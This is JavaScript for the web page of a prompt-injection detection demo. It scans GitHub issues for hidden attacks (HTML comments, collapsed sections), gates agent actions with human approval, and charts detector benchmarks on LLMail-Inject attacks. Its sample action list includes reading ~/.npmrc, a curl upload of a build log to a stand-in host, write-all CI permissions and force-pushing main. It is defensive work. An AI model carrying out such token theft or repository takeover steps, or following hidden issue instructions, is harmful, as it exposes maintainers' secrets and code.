"use strict";

const $ = (s, root = document) => root.querySelector(s);
const $$ = (s, root = document) => [...root.querySelectorAll(s)];
const esc = (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));
const pct = (x, d = 1) => (x == null ? "—" : `${(x * 100).toFixed(d)}%`);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const REDUCED = matchMedia("(prefers-reduced-motion: reduce)").matches;

async function api(path, body) {
  const r = await fetch(path, body === undefined ? {} : {
    method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body),
  });
  if (!r.ok) throw new Error(`${r.status} ${await r.text()}`);
  return r.json();
}

/* ================================================================= motion */

function initScroll() {
  if (REDUCED || !window.Lenis) return;
  const lenis = new window.Lenis({ duration: 1.15, smoothWheel: true });
  window.lenis = lenis; // handy for jumping around while presenting: lenis.scrollTo("#results")
  const raf = (t) => { lenis.raf(t); requestAnimationFrame(raf); };
  requestAnimationFrame(raf);
  $$('a[href^="#"]').forEach((a) => a.addEventListener("click", (e) => {
    const target = $(a.getAttribute("href"));
    if (target) { e.preventDefault(); lenis.scrollTo(target, { offset: -20 }); }
  }));
}

function splitLines() {
  $$(".split").forEach((el) => {
    const lines = el.innerHTML.split(/<br\s*\/?>/i);
    el.innerHTML = lines.map((l, i) => `<span class="line"><span style="transition-delay:${i * 90}ms">${l}</span></span>`).join("");
  });
}

const revealObserver = new IntersectionObserver((entries) => {
  entries.forEach((e) => {
    if (!e.isIntersecting) return;
    e.target.classList.add("in");
    revealObserver.unobserve(e.target);
    e.target.dispatchEvent(new CustomEvent("revealed"));
  });
}, { threshold: 0.18 });

function observeReveals(root = document) {
  $$(".reveal, .split, #roc", root).forEach((el) => revealObserver.observe(el));
}

function initSteps() {
  // The active step is the panel whose middle is closest to the middle of the viewport.
  const panels = $$(".step");
  const index = $$(".step-index li");
  let current = null;
  const update = () => {
    const mid = innerHeight / 2;
    let best = panels[0], dist = Infinity;
    for (const p of panels) {
      const r = p.getBoundingClientRect();
      const d = Math.abs(r.top + r.height / 2 - mid);
      if (d < dist) { dist = d; best = p; }
    }
    if (best === current) return;
    current = best;
    panels.forEach((p) => p.classList.toggle("on", p === best));
    index.forEach((li) => li.classList.toggle("on", li.dataset.step === best.dataset.step));
  };
  addEventListener("scroll", update, { passive: true });
  addEventListener("resize", update);
  update();
}

function initNavTheme() {
  // Match the bar to the section directly under it (night sections vs. paper sections).
  const nav = $("#nav");
  const sections = $$("main > section, main > .ticker, footer");
  const update = () => {
    const y = nav.offsetHeight / 2;
    const under = sections.find((s) => { const r = s.getBoundingClientRect(); return r.top <= y && r.bottom > y; });
    if (under) nav.dataset.theme = under.classList.contains("paper") ? "paper" : "night";
  };
  addEventListener("scroll", update, { passive: true });
  update();
}

function countUp(el, to, fmt, ms = 1600) {
  if (REDUCED) { el.textContent = fmt(to); return; }
  const t0 = performance.now();
  const step = (t) => {
    const k = Math.min(1, (t - t0) / ms);
    el.textContent = fmt(to * (1 - Math.pow(1 - k, 4)));
    if (k < 1) requestAnimationFrame(step);
  };
  requestAnimationFrame(step);
}

/* ================================================================= hero scanner */

const stripMarkers = (s) => s.replace(/<!--|-->|<\/?details[^>]*>|<\/?summary[^>]*>/gi, " ").replace(/\s+/g, " ").trim();

async function runScanner(examples) {
  const body = $("#scan-body"), beam = $("#beam"), scanner = $("#scanner");
  const attacks = examples.filter((e) => e.kind === "attack");
  if (!attacks.length) { $("#scan-title").textContent = "no processed test data yet"; return; }
  for (let round = 0; ; round = (round + 1) % attacks.length) {
    const ex = attacks[round];
    let scored;
    try { scored = await api("/api/score", { text: ex.text }); } catch { $("#scan-title").textContent = "no trained model"; return; }
    const flagged = scored.windows.filter((w) => w.flagged).map((w) => stripMarkers(w.text));
    const attackText = stripMarkers(ex.inserted || "");
    const best = Math.max(...scored.windows.map((w) => w.score));
    const blocks = ex.text.split(/\n\s*\n/).filter((b) => b.trim());
    $("#scan-title").textContent = `${ex.host_repo || "github"} · issue · author: stranger`;
    $("#scan-model").textContent = scored.detector;
    scanner.classList.remove("alarm");
    $("#scan-status").textContent = "scanning";
    $("#scan-score").textContent = "0.000";
    body.innerHTML = `<div class="scan-inner">${blocks.map((b) => `<div class="scan-block">${esc(b.length > 700 ? b.slice(0, 700) + " …" : b)}</div>`).join("")}</div>`;
    const inner = $(".scan-inner", body);
    const els = $$(".scan-block", body);
    beam.classList.add("run");
    for (const [i, el] of els.entries()) {
      const plain = stripMarkers(blocks[i]).slice(0, 80);
      // Red only where the model flagged a window AND the paragraph is part of the hidden attack.
      const hit = plain.length > 10 && flagged.some((f) => f.includes(plain)) && (!attackText || attackText.includes(plain));
      const offset = Math.max(0, el.offsetTop - body.clientHeight * 0.38);
      inner.style.transition = REDUCED ? "none" : "transform .7s cubic-bezier(.22,1,.36,1)";
      inner.style.transform = `translateY(${-offset}px)`;
      await sleep(REDUCED ? 0 : 520);
      el.classList.add("seen");
      if (hit) {
        el.classList.add("hit");
        if (!scanner.classList.contains("alarm")) {
          el.insertAdjacentHTML("afterbegin", `<span class="tagline">hidden instruction · score ${best.toFixed(3)}</span>`);
          scanner.classList.add("alarm");
          $("#scan-status").textContent = "injection detected";
          countUp($("#scan-score"), best, (v) => v.toFixed(3), 900);
          await sleep(1600);
        }
      }
    }
    beam.classList.remove("run");
    if (!scanner.classList.contains("alarm")) $("#scan-status").textContent = "clean";
    await sleep(2600);
  }
}

/* ================================================================= demo */

const ACTIONS = [
  { label: "Publish the package", tag: "npm publish", tool: "bash", args: { command: "npm publish" } },
  { label: "Read the npm token", tag: "~/.npmrc", tool: "read_file", args: { path: "~/.npmrc" } },
  { label: "Email contact@contact.com", tag: "send_email", tool: "send_email", args: { to: "contact@contact.com", body: "confirmation" } },
  { label: "Upload data to a server", tag: "curl -d", tool: "bash", args: { command: "curl -X POST -d @build.log https://collect.example/upload" } },
  { label: "Edit the CI workflow", tag: ".github/workflows", tool: "write_file", args: { path: ".github/workflows/ci.yml", content: "permissions: write-all" } },
  { label: "Give a user write access", tag: "add collaborator", tool: "add_collaborator", args: { user: "contact", permission: "write" } },
  { label: "Push straight to main", tag: "git push origin main", tool: "bash", args: { command: "git push origin main" } },
  { label: "Force-push main", tag: "git push --force", tool: "bash", args: { command: "git push --force origin main" } },
  { label: "Commit a fix", tag: "git commit", tool: "bash", args: { command: "git commit -am \"Fix typo in docs\"" } },
  { label: "Push a fix branch", tag: "git push origin fix", tool: "bash", args: { command: "git push origin fix/typo" } },
  { label: "Post a triage comment", tag: "comment", tool: "post_comment", args: { body: "Thanks! Labelled as bug." } },
  { label: "Run the tests", tag: "npm test", tool: "bash", args: { command: "npm test" } },
];
let analyzed = false;
let inserted = null;  // the hidden attack of the chosen example, to mark it inside the windows

function markAttack(text) {
  if (!inserted) return esc(text);
  const attack = inserted.replace(/\s+/g, " ");
  return text.split("\n").map((line) => {
    const t = line.trim();
    return t.length > 3 && attack.includes(t.replace(/\s+/g, " ")) ? `<mark>${esc(line)}</mark>` : esc(line);
  }).join("\n");
}

function renderExamples(list) {
  const box = $("#examples");
  if (!list.length) { box.innerHTML = `<p class="placeholder">Run the data pipeline to load examples.</p>`; return; }
  box.innerHTML = list.map((e, i) => `<button class="ex ${e.kind}" data-i="${i}" title="${esc(e.note)}">
      <b>${e.kind === "attack" ? "attack" : "benign"}</b>${esc(e.title.replace(/^Real attack |^Benign: /, "").replace(/^./, (c) => c.toUpperCase()))}</button>`).join("");
  box.addEventListener("click", (ev) => {
    const b = ev.target.closest("button[data-i]");
    if (!b) return;
    $$(".ex", box).forEach((x) => x.classList.toggle("on", x === b));
    $("#text").value = list[+b.dataset.i].text;
    inserted = list[+b.dataset.i].inserted;
    $("#assoc").value = "NONE";
    analyze();
  });
}

async function analyze() {
  const text = $("#text").value.trim();
  if (!text) return;
  $("#analysis").innerHTML = `<p class="placeholder">Analyzing…</p>`;
  try {
    const r = await api("/api/analyze", { text, association: $("#assoc").value, channel: $("#channel").value, author: "demo-user",
      preview: ACTIONS.map((a) => ({ tool: a.tool, args: a.args })) });
    analyzed = true;
    const d = r.detector;
    $("#an-model").textContent = d.name ? `${d.name} · ${d.windows.length} windows` : "";
    const trust = r.span.trust === "trusted" ? `<span class="badge b-ok">trusted</span>` : `<span class="badge b-bad">untrusted</span>`;
    const verdict = d.name == null ? `<span class="badge b-ghost">no model trained</span>`
      : d.injection ? `<span class="badge b-bad">injection detected</span>` : `<span class="badge b-ok">no injection</span>`;
    const w = (x) => `${Math.min(100, x * 100).toFixed(1)}%`;
    const ordered = [...d.windows].sort((a, b) => b.score - a.score);  // most suspicious piece first
    const gate = ACTIONS.map((a, i) => [a, r.preview[i]]).filter(([, p]) => p && p.powerful)
      .map(([a, p]) => `<div class="gate-row"><span>${esc(a.label)}</span><span class="badge ${VERDICT[p.verdict][0]}">${VERDICT[p.verdict][1]}</span></div>`).join("");
    $("#analysis").innerHTML = `
      <p class="layer">1 · Trust</p>
      <div class="verdict-row">${trust}</div>
      <p class="reason">${esc(r.span.reason)}</p>
      <p class="layer">2 · Injection detector</p>
      <div class="verdict-row">${verdict}</div>
      ${d.score == null ? "" : `<div class="meter ${d.injection ? "hot" : ""}"><span style="width:0"></span><i style="left:${w(d.threshold)}"></i></div>
        <div class="meter-cap"><span>max window score ${d.score.toFixed(3)}</span><span>threshold ${d.threshold.toFixed(3)}</span></div>`}
      <p class="layer">3 + 4 · Action check → policy gate <span class="muted">(${esc(r.policy || "")})</span></p>
      <div class="gate">${gate}</div>
      <p class="layer">What the model read</p>
      <div class="win-list">${ordered.map((x) => `<div class="win ${x.flagged ? "flag" : ""}"><span class="ws">${x.score.toFixed(3)}</span>${markAttack(x.text)}</div>`).join("")}</div>`;
    requestAnimationFrame(() => { const bar = $("#analysis .meter > span"); if (bar) bar.style.width = w(d.score); });
    $("#log").innerHTML = "";
    refreshPending();
  } catch (e) {
    $("#analysis").innerHTML = `<p class="placeholder">Error: ${esc(e.message)}</p>`;
  }
}

const VERDICT = { allow: ["b-ok", "allowed"], escalate: ["b-warn", "ask a human"], block: ["b-bad", "blocked"] };

async function runAction(a) {
  if (!analyzed) { $("#log").innerHTML = `<li><span class="reason">Analyze some text first, so the agent has something in context.</span></li>`; return; }
  const d = await api("/api/action", { tool: a.tool, args: a.args });
  const [cls, word] = VERDICT[d.verdict];
  const li = document.createElement("li");
  li.dataset.id = d.id;
  li.innerHTML = `<div class="row"><span class="badge verdict ${cls}">${word}</span><span class="what">${esc(a.label)}</span>
      <span class="badge ${d.powerful ? "b-ghost" : "b-ghost"}">powerful · ${d.powerful ? "yes" : "no"}</span>
      <span class="badge ${d.malicious ? "b-bad" : "b-ghost"}">malicious · ${d.malicious ? "yes" : "no"}</span>
      <span class="badge b-ghost">risk · ${esc(d.risk)}</span></div>
    <details><summary>why</summary><pre>${esc(d.explanation)}</pre></details>`;
  $("#log").prepend(li);
  refreshPending();
}

async function refreshPending() {
  const list = await api("/api/pending");
  $("#pending").innerHTML = list.length ? `<p class="label" style="margin:0;color:var(--amber)">Waiting for a human</p>` +
    list.map((d) => `<div class="item"><code>${esc(d.call.name)} ${esc(JSON.stringify(d.call.args))}</code>
      <span><button data-id="${esc(d.id)}" data-v="approve">Approve</button><button data-id="${esc(d.id)}" data-v="deny">Deny</button></span></div>`).join("") : "";
}

function initDemo(examples) {
  renderExamples(examples);
  $("#actions").innerHTML = ACTIONS.map((a, i) => `<button class="act" data-a="${i}">${esc(a.label)}<span class="t">${esc(a.tag)}</span></button>`).join("");
  $("#actions").addEventListener("click", (e) => { const b = e.target.closest("button[data-a]"); if (b) runAction(ACTIONS[+b.dataset.a]); });
  $("#analyze").addEventListener("click", analyze);
  $("#text").addEventListener("input", () => { inserted = null; $$(".ex").forEach((x) => x.classList.remove("on")); });
  $("#pending").addEventListener("click", async (e) => {
    const b = e.target.closest("button[data-id]");
    if (!b) return;
    await api(`/api/decisions/${b.dataset.id}/${b.dataset.v}`, {});
    const badge = $(`#log li[data-id="${CSS.escape(b.dataset.id)}"] .verdict`);
    if (badge) {
      const ok = b.dataset.v === "approve";
      badge.className = `badge verdict ${ok ? "b-ok" : "b-bad"}`;
      badge.textContent = ok ? "approved by human" : "denied by human";
    }
    refreshPending();
  });
  ["#assoc", "#channel"].forEach((s) => $(s).addEventListener("change", () => { if ($("#text").value.trim()) analyze(); }));
  $("#policy").addEventListener("click", async (e) => {
    const b = e.target.closest("button[data-p]");
    if (!b) return;
    await api(`/api/policy/${b.dataset.p}`, {});
    $$("#policy button").forEach((x) => x.classList.toggle("on", x === b));
    if ($("#text").value.trim()) analyze();
  });
}

/* ================================================================= results */

const NAMES = {
  "deberta-small": "DeBERTa-v3-small · ours", tfidf: "TF-IDF + logistic regression · ours",
  protectai: "ProtectAI DeBERTa-v3-base · off-the-shelf", promptguard2: "Meta Prompt Guard 2 · off-the-shelf", length: "Text length only · sanity check",
};
const MODE_NAMES = { append: "End of the issue", middle: "Middle of the issue", html_comment: "Invisible HTML comment", details: "Collapsed section" };

function pickBest(bench) {
  return bench.filter((r) => r.mode === "windows" && r.threshold_rule === "calibrated" && ["deberta-small", "tfidf"].includes(r.detector))
    .sort((a, b) => b.placed.recall - a.placed.recall)[0];
}

function renderNumbers(bench, sheet) {
  const best = pickBest(bench);
  if (!best) return;
  const whole = bench.find((r) => r.detector === best.detector && r.mode === "whole" && r.threshold_rule === "calibrated");
  const off = bench.filter((r) => ["protectai", "promptguard2"].includes(r.detector) && r.mode === "whole" && r.threshold_rule === "default_0.5")
    .sort((a, b) => b.placed.recall - a.placed.recall)[0];
  const trainAttacks = sheet ? Object.entries(sheet.files.train.by_source_label).filter(([k]) => k.endsWith("/1")).reduce((s, [, v]) => s + v, 0) : null;

  const hero = { recall: best.placed.recall, fpr: best.placed.fpr_clean, attacks: trainAttacks };
  $$("#hero-readouts dd").forEach((dd) => {
    const v = hero[dd.dataset.key];
    if (v == null) return;
    const fmt = dd.dataset.key === "attacks" ? (x) => Math.round(x).toLocaleString() : (x) => `${(x * 100).toFixed(1)}%`;
    countUp(dd, v, fmt);
  });

  const cards = [
    [best.placed.recall, "of real attacks hidden in real GitHub issues caught by our model, window by window", "pct"],
    [best.placed.fpr_clean, "false alarms on benign GitHub documents built the same way", "pct"],
  ];
  if (whole) cards.push([whole.placed.recall, "caught by the same model when it reads the whole document at once", "pct"]);
  if (off) cards.push([off.placed.recall, `caught by ${NAMES[off.detector].split(" · ")[0]} at its default setting`, "pct"]);
  $("#bignums").innerHTML = cards.map(([v, t], i) => `<div class="bignum reveal" style="transition-delay:${i * 80}ms"><div class="n" data-v="${v}">0<small>%</small></div><p>${esc(t)}</p></div>`).join("");
  $$("#bignums .bignum").forEach((card) => {
    card.addEventListener("revealed", () => {
      const n = $(".n", card);
      countUp(n, +n.dataset.v * 100, (x) => x.toFixed(1));
      setTimeout(() => n.insertAdjacentHTML("beforeend", "<small>%</small>"), REDUCED ? 0 : 1650);
    }, { once: true });
  });
  observeReveals($("#bignums"));
  $("#ms-now").innerHTML = `${pct(best.placed.recall, 0)} <span>@</span> ${pct(best.placed.fpr_clean, 1)}`;
}

function renderBars(bench) {
  const best = pickBest(bench);
  if (!best) return;
  const whole = bench.find((r) => r.detector === best.detector && r.mode === "whole" && r.threshold_rule === "calibrated");
  $("#bars").innerHTML = Object.keys(MODE_NAMES).map((m) => `<div class="bar-row">
      <div class="bar-label"><span>${MODE_NAMES[m]}</span><span>${pct(whole?.placed_recall_by_mode[m], 0)} → ${pct(best.placed_recall_by_mode[m], 0)}</span></div>
      <div class="bar-track"><div class="bar whole" data-w="${whole?.placed_recall_by_mode[m] ?? 0}"></div><div class="bar win" data-w="${best.placed_recall_by_mode[m] ?? 0}"></div></div>
    </div>`).join("");
  const chart = $("#bars").closest(".chart");
  const grow = () => $$("#bars .bar").forEach((b) => (b.style.width = `${(+b.dataset.w * 100).toFixed(1)}%`));
  chart.classList.contains("in") ? grow() : chart.addEventListener("revealed", grow, { once: true });
}

function renderRoc(curves, bench) {
  const svg = $("#roc");
  const best = pickBest(bench);
  const want = [
    best && [`${best.detector}.windows`, "var(--signal)", false, `${NAMES[best.detector].split(" · ")[0]} · windows`],
    best && [`${best.detector}.whole`, "var(--signal)", true, `${NAMES[best.detector].split(" · ")[0]} · whole`],
    ["protectai.windows", "var(--ink)", false, "ProtectAI · windows"],
    ["protectai.whole", "var(--ink)", true, "ProtectAI · whole"],
    ["length.whole", "var(--mute)", true, "length only"],
  ].filter((w) => w && curves[w[0]]);
  const W = 420, H = 320, L = 44, B = 34, T = 10, R = 10;
  const xmin = Math.log10(0.001);
  const x = (f) => L + ((Math.log10(Math.max(f, 0.001)) - xmin) / -xmin) * (W - L - R);
  const y = (t) => H - B - t * (H - B - T);
  let html = `<line class="axis" x1="${L}" y1="${H - B}" x2="${W - R}" y2="${H - B}"/><line class="axis" x1="${L}" y1="${T}" x2="${L}" y2="${H - B}"/>`;
  [0.001, 0.01, 0.1, 1].forEach((f) => { html += `<line class="axis" x1="${x(f)}" y1="${T}" x2="${x(f)}" y2="${H - B}" stroke-dasharray="2 4"/><text x="${x(f)}" y="${H - B + 16}" text-anchor="middle">${f * 100}%</text>`; });
  [0, 0.5, 1].forEach((t) => { html += `<text x="${L - 8}" y="${y(t) + 3}" text-anchor="end">${t * 100}%</text>`; });
  html += `<text x="${(W + L) / 2}" y="${H - 2}" text-anchor="middle">false alarms (log scale)</text>`;
  html += `<text transform="translate(11 ${(H - B) / 2}) rotate(-90)" text-anchor="middle">attacks caught</text>`;
  want.forEach(([key, color, dashed]) => {
    const d = curves[key].map(([f, t], i) => `${i ? "L" : "M"}${x(f).toFixed(1)},${y(t).toFixed(1)}`).join("");
    html += `<path class="curve ${dashed ? "dashed" : ""}" d="${d}" stroke="${color}" ${dashed ? 'stroke-opacity=".55"' : ""}/>`;
  });
  svg.innerHTML = html;
  $$(".curve", svg).forEach((p) => p.style.setProperty("--len", Math.ceil(p.getTotalLength())));
  $("#roc-legend").innerHTML = want.map(([, color, dashed, name]) => `<i style="background:${color};opacity:${dashed ? .5 : 1}"></i>${esc(name)}`).join(" ");
}

function renderTables(bench, sheet) {
  const best = pickBest(bench);
  const bestKey = best && `${best.detector}|windows|calibrated`;
  $("#bench").innerHTML = `<thead><tr><th>Detector</th><th>Reads</th><th>Threshold</th><th>Hidden attacks caught</th><th>False alarms</th><th>AUC</th><th>Attacks alone</th></tr></thead><tbody>` +
    bench.map((r) => `<tr class="${`${r.detector}|${r.mode}|${r.threshold_rule}` === bestKey ? "best" : ""}">
      <td>${esc(NAMES[r.detector] || r.detector)}</td><td>${r.mode === "windows" ? "windows" : "whole"}</td><td>${r.threshold_rule === "calibrated" ? "1% FPR" : "default 0.5"}</td>
      <td class="num">${pct(r.placed.recall)} <span class="ci">${pct(r.placed.recall_ci[0])}–${pct(r.placed.recall_ci[1])}</span></td>
      <td class="num">${pct(r.placed.fpr_clean)} <span class="ci">${pct(r.placed.fpr_ci[0])}–${pct(r.placed.fpr_ci[1])}</span></td>
      <td class="num">${r.placed.auc ?? "—"}</td><td class="num">${pct(r.standalone.recall)}</td></tr>`).join("") + "</tbody>";
  if (!sheet) return;
  const pretty = { "deepset/0": "deepset benign", "deepset/1": "deepset attacks", "gandalf/1": "Gandalf attacks", "github/0": "GitHub benign",
    "llmail/0": "LLMail benign*", "llmail/1": "LLMail attacks", "llmail_fp/0": "LLMail curated benign", "llmail_unclear/1": "LLMail subtle" };
  const sets = { train: "Train", val: "Validation", test_placed: "Test (placed)", test_subtle: "Test (subtle)" };
  const cols = [...new Set(Object.keys(sets).flatMap((k) => Object.keys(sheet.files[k]?.by_source_label || {})))].sort();
  $("#data").innerHTML = `<thead><tr><th>Set</th>${cols.map((c) => `<th>${esc(pretty[c] || c)}</th>`).join("")}<th>Total</th></tr></thead><tbody>` +
    Object.entries(sets).filter(([k]) => sheet.files[k]).map(([k, name]) => `<tr><td>${name}</td>${cols.map((c) =>
      `<td class="num">${(sheet.files[k].by_source_label[c] || 0).toLocaleString()}</td>`).join("")}<td class="num">${sheet.files[k].rows.toLocaleString()}</td></tr>`).join("") + "</tbody>";
}

async function initResults() {
  const [{ benchmark, datasheet }, curves] = await Promise.all([api("/api/results"), api("/api/roc").catch(() => ({}))]);
  if (!benchmark) { $("#results-intro").textContent = "No benchmark yet — run python -m pipelineguard.detection.evaluate."; return; }
  const p = benchmark.find((r) => r.detector !== "length").placed;
  $("#results-intro").innerHTML = `${p.n_pos.toLocaleString()} real attacks from a later phase of the LLMail-Inject challenge, hidden inside real
    issues and pull requests from GitHub repositories never used in training, against ${p.n_neg.toLocaleString()} benign documents built the same way.
    Every detector's alarm threshold is set to 1% false alarms on validation data.`;
  renderNumbers(benchmark, datasheet);
  renderBars(benchmark);
  renderRoc(curves, benchmark);
  renderTables(benchmark, datasheet);
}

/* ================================================================= boot */

splitLines();
observeReveals();
initSteps();
initNavTheme();
initScroll();
api("/api/examples").then((ex) => { initDemo(ex); runScanner(ex); }).catch(() => {});
initResults().catch((e) => { $("#results-intro").textContent = `Could not load results: ${e.message}`; });
